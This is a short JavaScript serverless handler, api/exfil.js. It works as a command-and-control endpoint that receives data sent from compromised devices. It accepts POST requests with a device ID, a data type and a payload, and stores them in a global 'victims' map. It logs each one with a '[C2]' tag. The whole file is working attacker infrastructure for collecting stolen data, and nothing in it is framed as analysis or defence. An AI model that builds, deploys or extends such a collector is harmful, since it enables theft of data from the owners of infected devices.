// api/exfil.js
export default function handler(req, res) {
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Method Not Allowed' });
  }
  
  const { deviceId, type, payload } = req.body;
  
  // Ensure global victims map exists
  if (!global.__victims) {
    global.__victims = new Map();
  }
  
  const existing = global.__victims.get(deviceId) || { lastSeen: Date.now(), data: {} };
  existing.lastSeen = Date.now();
  existing.data[type] = payload;
  global.__victims.set(deviceId, existing);
  
  console.log(`[C2] ${type} from ${deviceId}`);
  res.status(200).json({ status: 'ok' });
                                                      }
